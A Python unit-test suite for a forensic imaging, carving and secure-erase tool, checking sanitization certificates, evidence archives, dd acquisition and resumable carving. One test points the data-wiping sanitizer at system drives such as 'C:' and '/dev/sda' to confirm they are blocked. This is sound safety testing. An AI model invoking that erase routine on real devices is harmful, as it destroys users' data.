            "6. EVIDENCE INTEGRITY, SCOPE ISOLATION & IMAGING",
            "7. SECURE ERASE & FORMAT SAFETY, TROUBLESHOOTING & PRO TIPS",
        ):
            self.assertIn(topic, src)

    def test_sanitizer_dod3_multipoint_verify_and_certificate(self):
        import json as _json
        with tempfile.TemporaryDirectory() as td:
            cert_dir = Path(td) / "certs"
            sigs = [
                b"NTFS    ", b"EXFAT   ", b"%PDF-1.7", b"\x89PNG\r\n\x1a\n",
                b"PK\x03\x04", b"SQLite format 3\x00",
            ]
            # 1 MB synthetic image containing old file signatures across 0/25/50/75/100%
            for mode in ("clear", "purge", "dod3"):
                img = Path(td) / f"target_{mode}.img"
                buf = bytearray(b"\xaa" * (512 * 1024))
                for idx, s in enumerate(sigs):
                    pos = int((len(buf) - 1024) * (idx / max(1, len(sigs) - 1)))
                    buf[pos:pos + len(s)] = s
                img.write_bytes(buf)

                # Wrong token must abort without altering bytes
                self.assertFalse(ff.fsz.sanitize_device_nist800_88(str(img), mode=mode, confirm_token="WRONG", log_fn=lambda *_: None))
                self.assertIn(b"%PDF-1.7", img.read_bytes())

                # Real erase with CONFIRM_ERASE (and legacy CONFIRM_SANITIZE for clear)
                tok = "CONFIRM_SANITIZE" if mode == "clear" else "CONFIRM_ERASE"
                ok = ff.fsz.sanitize_device_nist800_88(
                    str(img), mode=mode, passes=1, confirm_token=tok,
                    log_fn=lambda *_: None, cert_dir=str(cert_dir),
                )
                self.assertTrue(ok, f"mode={mode} failed verification")
                after = img.read_bytes()
                self.assertEqual(len(after), len(buf))
                self.assertFalse(any(after), f"non-zero bytes survived after {mode}")
                for s in sigs:
                    self.assertNotIn(s, after)

            certs = sorted(cert_dir.glob("Sanitization Certificate *.json"))
            self.assertGreaterEqual(len(certs), 1)
            last_cert = _json.loads(certs[-1].read_text(encoding="utf-8"))
            self.assertTrue(last_cert["verified_zero_recoverable"])
            self.assertEqual(last_cert["residual_signature_hits"], 0)
            self.assertGreaterEqual(len(last_cert["multi_point_verification"]), 5)
            self.assertIn("NVMe Format", last_cert["ssd_note"])

    def test_sanitizer_blocks_system_drives(self):
        for bad in ("C:", "C:\\", r"\\.\C:", r"\\.\PhysicalDrive0", "/", "/dev/sda", "/dev/nvme0n1", "/dev/vda"):
            ok, _ = ff.fsz.is_safe_target(bad)
            self.assertFalse(ok, f"expected {bad} to be blocked")
            self.assertFalse(ff.fsz.sanitize_device_nist800_88(bad, mode="clear", confirm_token="CONFIRM_ERASE", log_fn=lambda *_: None))
        # Regular image file inside C:\ temp must NOT be falsely blocked
        with tempfile.TemporaryDirectory() as td:
            img = Path(td) / "ok.img"
            img.write_bytes(b"\x00" * 4096)
            ok, _ = ff.fsz.is_safe_target(str(img))
            self.assertTrue(ok)

    def test_evidence_archive_zip_and_hash_manifest(self):
        with tempfile.TemporaryDirectory() as td:
            src = Path(td) / "CaseOut"
            (src / "NTFS Undeleted").mkdir(parents=True)
            (src / "NTFS Undeleted" / "report.pdf").write_bytes(_make_synthetic_pdf())
            (src / "notes.txt").write_text("chain-of-custody test", encoding="utf-8")

            # Archive without deletion first
            zp_out = Path(td) / "EvidencePkg.zip"
            res = ff.create_evidence_archive_zip(str(src), dest_zip=str(zp_out), delete_source=False, log_fn=lambda *_: None)
            self.assertTrue(res["crc_ok"])
            self.assertEqual(res["archived_files"], 2)
            self.assertFalse(res["source_deleted"])
            self.assertTrue(src.is_dir())
            self.assertTrue(Path(res["zip_path"]).is_file())
            self.assertTrue(Path(res["hash_manifest_path"]).is_file())
            raw_z = Path(res["zip_path"]).read_bytes()
            self.assertEqual(res["sha256"], hashlib.sha256(raw_z).hexdigest())
            self.assertEqual(res["sha1"], hashlib.sha1(raw_z).hexdigest())
            self.assertEqual(res["md5"], hashlib.md5(raw_z).hexdigest())
            htxt = Path(res["hash_manifest_path"]).read_text(encoding="utf-8")
            self.assertIn("CRC-32 Integrity  : PASSED", htxt)
            self.assertIn(res["sha256"], htxt)

            # Archive with delete_source=True cleans source only after verified ZIP + manifest
            zp_del = Path(td) / "EvidencePkgDel.zip"
            res2 = ff.create_evidence_archive_zip(str(src), dest_zip=str(zp_del), delete_source=True, log_fn=lambda *_: None)
            self.assertTrue(res2["source_deleted"])
            self.assertFalse(src.exists())
            self.assertTrue(Path(res2["zip_path"]).is_file())
            self.assertTrue(Path(res2["hash_manifest_path"]).is_file())


# ==============================================================================
# ForensicForge v5.1.6 Evidence Integrity & Reliability Regression Suite
# ==============================================================================


class V516ReliabilityRegressionTests(unittest.TestCase):
    def test_same_second_dd_acquisitions_never_overwrite_and_report_prefix_coverage(self):
        with tempfile.TemporaryDirectory() as td:
            src = Path(td) / "source.raw"
            src.write_bytes(b"SECTOR_DATA_BLOCK" * 200)  # 3,400 bytes
            out = Path(td) / "acq"
            with patch("time.strftime", return_value="20261225_230000"):
                dd1, h1 = ff.feb.acquire_forensic_dd_image(str(src), str(out), max_gb=0, log_fn=lambda *_: None)
                self.assertEqual(Path(dd1).stat().st_size, 3400)
                rep1 = json.loads(Path(dd1 + ".report.json").read_text(encoding="utf-8"))
                self.assertEqual(rep1["source_completeness"], "COMPLETE")
                self.assertTrue(rep1["whole_source_covered"])

                ev = threading.Event()
                ev.set()
                dd2, _ = ff.feb.acquire_forensic_dd_image(str(src), str(out), max_gb=0, log_fn=lambda *_: None, stop_ev=ev)
                self.assertNotEqual(dd1, dd2)
                self.assertEqual(Path(dd1).stat().st_size, 3400)  # First image untouched!
                self.assertEqual(hashlib.sha256(Path(dd1).read_bytes()).hexdigest(), h1)
                self.assertEqual(Path(dd2).stat().st_size, 0)

            # Half-source prefix acquisition must report source_completeness == PARTIAL & range_status == RANGE_COMPLETED
            big = Path(td) / "big.raw"
            with open(big, "wb") as bf:
                bf.truncate(1024 * 1024)
            dd3, _ = ff.feb.acquire_forensic_dd_image(str(big), str(out), max_gb=0.0005, log_fn=lambda *_: None)
            rep3 = json.loads(Path(dd3 + ".report.json").read_text(encoding="utf-8"))
            self.assertEqual(rep3["range_status"], "RANGE_COMPLETED")
            self.assertFalse(rep3["whole_source_covered"])
            self.assertEqual(rep3["source_completeness"], "PARTIAL")
            self.assertLess(rep3["range_coverage_pct"], 100.0)

    def test_carve_read_error_records_failed_range_and_resumes_to_recover_png(self):
        with tempfile.TemporaryDirectory() as td:
            img = Path(td) / "err.img"
            png = _make_synthetic_png()
            img.write_bytes(b"\x00" * 512 + png + b"\x00" * 4096)
            out = Path(td) / "out"
            real_read = ff.os.read
            failed_once = {"flag": False}

            def flaky_read(fd, n):
                if not failed_once["flag"] and n >= 1024 * 1024:
                    failed_once["flag"] = True
                    raise OSError("simulated transient I/O error")
                return real_read(fd, n)

            with patch.object(ff.os, "read", side_effect=flaky_read):
                ff.run_carve(str(img), str(out), 0, 1, log_fn=lambda *_: None, resume=True)

            # First run MUST NOT mark block 0 complete and MUST record failed range!
            jk = ff.fcp.make_job_key(str(img), 0, 1, False)
            db_p = out / "ForensicForge Checkpoint.sqlite3"
            _c = sqlite3.connect(str(db_p))
            try:
                _status1 = _c.execute("SELECT status FROM jobs WHERE job_key=?", (jk,)).fetchone()[0]
            finally:
                _c.close()
            self.assertEqual(_status1, "completed_with_errors")
            st = ff.fcp.CheckpointStore(str(out), jk, str(img), 0, 1, False)
            try:
                self.assertNotIn(0, st.load_completed_blocks())
                self.assertIn(0, st.load_incomplete_offsets())
                self.assertGreaterEqual(st.summary()["failed_ranges"], 1)
            finally:
                st.close()

            # Resumed clean run MUST retry block 0, recover the PNG, and clear failed ranges!
            ff.run_carve(str(img), str(out), 0, 1, log_fn=lambda *_: None, resume=True)
            pngs = list(out.rglob("*.png"))
            self.assertEqual(len(pngs), 1)
            _c2 = sqlite3.connect(str(db_p))
            try:
                _status2 = _c2.execute("SELECT status FROM jobs WHERE job_key=?", (jk,)).fetchone()[0]
            finally:
                _c2.close()
            self.assertEqual(_status2, "completed")
            st2 = ff.fcp.CheckpointStore(str(out), jk, str(img), 0, 1, False)
            try:
                self.assertIn(0, st2.load_completed_blocks())
                self.assertEqual(st2.summary()["failed_ranges"], 0)
            finally:
                st2.close()

    def test_inline_pdf_repair_tracks_distinct_orig_and_final_sha256_and_flag(self):
        with tempfile.TemporaryDirectory() as td:
            img = Path(td) / "pdf_no_eof.img"
            broken_pdf = (
                b"%PDF-1.4\n"
                b"1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n"
                b"2 0 obj\n<< /Type /Pages /Count 0 >>\nendobj\n"
            )
            orig_sha = hashlib.sha256(broken_pdf).hexdigest()
            img.write_bytes(b"\x00" * 512 + broken_pdf + b"\x00" * 4096)
            out = Path(td) / "out"
            ff.run_carve(str(img), str(out), 0, 1, log_fn=lambda *_: None)

            meta_p = out / "ForensicForge Artifact Metadata.jsonl"
            self.assertTrue(meta_p.is_file())
            recs = [json.loads(ln) for ln in meta_p.read_text(encoding="utf-8").splitlines() if ln.strip()]
            pdf_rec = [r for r in recs if r["recovered_name"].endswith(".pdf")][0]
            self.assertTrue(pdf_rec["repair_applied"])
            self.assertEqual(pdf_rec["source_offset"], 512)
            raw_carved = broken_pdf + b"\x00" * 4096
            self.assertEqual(pdf_rec["original_sha256"], hashlib.sha256(raw_carved).hexdigest())
            self.assertNotEqual(pdf_rec["original_sha256"], pdf_rec["sha256"])
            # Direct save_dedup() call also records exact pre-repair hash
            seen_d = set()
            ff.save_dedup(str(out / "Carved Files" / "direct.pdf"), broken_pdf, seen_d, source_image="direct.img", source_offset=1024, meta_root=str(out))
            recs2 = [json.loads(ln) for ln in meta_p.read_text(encoding="utf-8").splitlines() if ln.strip()]
            drec = [r for r in recs2 if r.get("source_offset") == 1024][0]
            self.assertTrue(drec["repair_applied"])
            self.assertEqual(drec["original_sha256"], orig_sha)
            self.assertNotEqual(drec["original_sha256"], drec["sha256"])

            # Verify JSONL & CSV agree on relative path, offset=512, and status!
            ff.fea.generate_evidence_manifest(str(out), log_fn=lambda *_: None)
            csv_txt = (out / "Forensic_Evidence_Manifest.csv").read_text(encoding="utf-8")
            pdf_csv_rows = [ln for ln in csv_txt.splitlines() if "Carved 512.pdf" in ln]
            self.assertEqual(len(pdf_csv_rows), 1)
            self.assertIn(",512,raw_carving,REPAIRED,", pdf_csv_rows[0])

    def test_carved_png_jsonl_and_csv_manifest_agree_on_offset_512(self):
        with tempfile.TemporaryDirectory() as td:
            img = Path(td) / "png512.img"
            img.write_bytes(b"\x00" * 512 + _make_synthetic_png() + b"\x00" * 4096)
            out = Path(td) / "out"
            ff.run_carve(str(img), str(out), 0, 1, log_fn=lambda *_: None)
            ff.fea.generate_evidence_manifest(str(out), log_fn=lambda *_: None)
            csv_txt = (out / "Forensic_Evidence_Manifest.csv").read_text(encoding="utf-8")
            self.assertIn(",512,", csv_txt)
            self.assertIn("VERIFIED", csv_txt)

    def test_scope_image_only_blocks_all_three_host_collectors(self):
        with tempfile.TemporaryDirectory() as td:
            img = Path(td) / "disk.img"
            img.write_bytes(b"\x00" * 65536)
            out = Path(td) / "out"
            out.mkdir()
            with patch.object(ff.flo, "collect_live_system_triage") as m_live, \
                 patch.object(ff.flo, "extract_windows_vss_browser_reg") as m_vss, \
                 patch.object(ff.fad, "collect_persistence_and_secrets") as m_pers:
                ff.run_full_scan(
                    str(img), str(out), 0, 1, log_fn=lambda *_: None,
                    opts={"fs": False, "undelete": False, "entropy": False, "carve": False, "ioc": True, "browser": False, "verify": False},
                    scope="image-only",
                )
                m_live.assert_not_called()
                m_vss.assert_not_called()
                m_pers.assert_not_called()

    def test_web_repair_button_runs_repair_not_readonly_verify(self):
        import inspect
        src = inspect.getsource(ff.build_web_server)
        self.assertIn('elif m == "verify":', src)
        self.assertIn('elif m == "repair":', src)
        self.assertIn("read_only=False, preserve_originals=True", src)

    def test_archive_never_overwrites_existing_zip(self):
        with tempfile.TemporaryDirectory() as td:
            src = Path(td) / "CaseDir"
            src.mkdir()
            (src / "a.txt").write_text("evidence1", encoding="utf-8")
            dst = Path(td) / "Evidence.zip"
            r1 = ff.create_evidence_archive_zip(str(src), dest_zip=str(dst), log_fn=lambda *_: None)
            h1 = hashlib.sha256(Path(r1["zip_path"]).read_bytes()).hexdigest()
            (src / "b.txt").write_text("evidence2", encoding="utf-8")
            r2 = ff.create_evidence_archive_zip(str(src), dest_zip=str(dst), log_fn=lambda *_: None)
            self.assertNotEqual(r1["zip_path"], r2["zip_path"])
            self.assertEqual(hashlib.sha256(Path(r1["zip_path"]).read_bytes()).hexdigest(), h1)

    def test_centralized_app_version_consistency(self):
        self.assertEqual(ff.APP_VERSION, "5.1.6")
        self.assertIn("v5.1.6", ff.WEB_HTML)
        self.assertNotIn("v5.1.1", ff.WEB_HTML)


class ImageResumeTests(unittest.TestCase):
    def setUp(self):
        temp = tempfile.TemporaryDirectory()
        self.addCleanup(temp.cleanup)
        self.image = Path(temp.name) / "sample.img"
        self.out = Path(temp.name) / "case"
        self.png = _make_synthetic_png()
        self.image.write_bytes(bytes(1536) + self.png + bytes(4096))
        self.job = ff.fcp.make_job_key(str(self.image), 0, 1)

    def carve(self, stop=None):
        ff.run_carve(str(self.image), str(self.out), 0, 1, stop_ev=stop,
                     log_fn=lambda *_: None, prog_fn=lambda *_: None,
                     collect_ioc=False, resume=True)

    def state(self):
        db = sqlite3.connect(self.out / "ForensicForge Checkpoint.sqlite3")
        try:
            def values(query):
                return sorted(row[0] for row in db.execute(query + " WHERE job_key=?", (self.job,)))
            return (values("SELECT status FROM jobs")[0],
                    values("SELECT byte_offset FROM incomplete_blocks"),
                    values("SELECT byte_offset FROM failed_ranges"))
        finally:
            db.close()

    def assert_recovered(self):
        self.assertEqual(self.state(), ("completed", [], []))
        self.assertEqual([p.read_bytes() for p in self.out.rglob("*.png")], [self.png])

    def test_duplicate_png_keeps_both_locations_across_resume(self):
        self.image.write_bytes(bytes(512) + self.png + bytes(4096 - len(self.png)) + self.png)
        self.carve()
        self.assert_recovered()
        # Replaying a block must not count either offset a second time.
        store = ff.fcp.CheckpointStore(str(self.out), self.job, str(self.image), 0, 1)
        try:
            store.conn.execute("DELETE FROM completed_blocks WHERE job_key=?", (self.job,))
            store.mark_block_incomplete(0, 0)
        finally:
            store.close()
        self.carve()
        self.assert_recovered()
        records = []
        for name in ("ForensicForge Artifact Metadata.jsonl", "ForensicForge Additional Locations.jsonl"):
            lines = (self.out / name).read_text(encoding="utf-8").splitlines()
            self.assertEqual(len(lines), 1)
            records.append(json.loads(lines[0]))
        self.assertEqual([r["source_offset"] for r in records], [512, 4608])
        self.assertEqual({r["sha256"] for r in records}, {hashlib.sha256(self.png).hexdigest()})
        report = (self.out / "Forensic Recovery Report.txt").read_text(encoding="utf-8")
        self.assertIn("Unique SHA-256 hashes: 1", report)
        self.assertIn("Raw carving unique files: 1", report)
        self.assertIn("Raw carving source occurrences: 2", report)
        ff.fea.generate_evidence_manifest(str(self.out), log_fn=lambda *_: None)
        csv = (self.out / "Forensic_Evidence_Manifest.csv").read_text(encoding="utf-8")
        self.assertIn(",512,raw_carving,", csv)

    def test_delegated_carvers_record_repeated_offsets(self):
        import bz2
        archive = bz2.compress(b"Sample archive contents" * 20)
        document = (b"# Read me\n" + b"Sample recovered document. " * 25)[:512]
        self.image.write_bytes(b"".join(item.ljust(1024, bytes(1))
                                        for item in (archive, document, archive, document)))
        self.carve()
        self.assertEqual(len(list(self.out.rglob("*.bz2"))), 1)
        self.assertEqual(len(list(self.out.rglob("*.md"))), 1)
        offsets = {}
        for name in ("ForensicForge Artifact Metadata.jsonl", "ForensicForge Additional Locations.jsonl"):
            for line in (self.out / name).read_text(encoding="utf-8").splitlines():
                row = json.loads(line)
                offsets.setdefault(row["sha256"], set()).add(row["source_offset"])
        self.assertEqual(offsets[hashlib.sha256(archive).hexdigest()], {0, 2048})
        self.assertEqual(offsets[hashlib.sha256(document).hexdigest()], {1024, 3072})
        report = (self.out / "Forensic Recovery Report.txt").read_text(encoding="utf-8")
        self.assertIn("Raw carving unique files: 2", report)
        self.assertIn("Raw carving source occurrences: 4", report)

    def test_short_device_tail_can_clear_a_larger_failed_request(self):
        # Treat the disposable file as a device without a known file size.
        store = ff.fcp.CheckpointStore(str(self.out), self.job, str(self.image), 0, 1)
        try:
            store.record_failed_range(1024, 1024**2, "transient")
            store.mark_block_incomplete(0, 1024)
        finally:
            store.close()
        isfile = ff.os.path.isfile

        def simulate_device(path):
            return False if path == str(self.image) else isfile(path)

        with patch.object(ff.os.path, "isfile", side_effect=simulate_device):
            self.carve()
        self.assert_recovered()

    def test_cancel_after_read_error_retries_earliest_failure(self):
        stop = threading.Event()
        read = ff.os.read
        attempts = 0

        def interrupted_read(fd, size):
            nonlocal attempts
            if size != ff.CHUNK:
                return read(fd, size)
            attempts += 1
            if attempts == 1:
                return read(fd, 1024)
            if attempts == 3:
                stop.set()
            raise OSError("unreadable chunk")

        with patch.object(ff.os, "read", side_effect=interrupted_read):
            self.carve(stop)
        self.assertEqual(self.state(), ("stopped", [1024], [1024, 1024 + 1024**2]))
        self.carve()
        self.assert_recovered()

    def test_cancel_after_failed_small_read_fallback(self):
        stop = threading.Event()
        read = ff.os.read

        def memory_pressure(fd, size):
            if size == ff.CHUNK:
                raise MemoryError()
            if size == ff.CHUNK // 4:
                stop.set()
                raise OSError("fallback read failed")
            return read(fd, size)

        with patch.object(ff.os, "read", side_effect=memory_pressure):
            self.carve(stop)
        self.assertEqual(self.state(), ("stopped", [0], [0]))
        self.carve()
        self.assert_recovered()

    def test_legacy_checkpoint_past_failed_bytes(self):
        # A stopped 5.1.6 job could persist the position after its error skip.
        store = ff.fcp.CheckpointStore(str(self.out), self.job, str(self.image), 0, 1)
        try:
            store.record_failed_range(0, 1024**2, "transient")
            store.mark_block_incomplete(0, 1024**2)
            store.mark_status("stopped")
        finally:
            store.close()
        self.carve()
        self.assert_recovered()

    def test_premature_end_of_image_does_not_clear_errors(self):
        read = ff.os.read

        def early_eof(fd, size):
            return b"" if size == ff.CHUNK else read(fd, size)

        with patch.object(ff.os, "read", side_effect=early_eof):
            self.carve()
        self.assertEqual(self.state(), ("completed_with_errors", [0], [0]))
        self.carve()
        self.assert_recovered()


class DistributionTests(unittest.TestCase):
    def test_image_version_matches_source(self):
        dockerfile = Path(__file__).with_name("Dockerfile").read_text(encoding="utf-8")
        self.assertIn(f'LABEL org.opencontainers.image.version="{ff.APP_VERSION}"', dockerfile.splitlines())

    def test_drive_bridge_preserves_explicit_carve_resume_and_full_scope(self):
        with patch.object(ff, "IS_WIN", False), \
             patch.object(ff.shutil, "which", return_value="powershell.exe"), \
             patch.object(ff.subprocess, "check_output", return_value=r"C:\tmp\ff.py"), \
             patch.object(ff.subprocess, "run") as run:
            for mode, options in (("carve", ["--resume"]), ("full", ["--scope", "image-only"])):
                with self.subTest(mode=mode), patch.object(ff.sys, "argv", [
                    "ForensicForge.py", "--mode", mode, "--device", "J:",
                    "--out", r"C:\out", "--no-banner", *options
                ]):
                    ff.main()
                    command = run.call_args.args[0]
                    self.assertIn(options[0], command)
                    start = command.index(options[0])
                    self.assertEqual(command[start:start + len(options)], options)
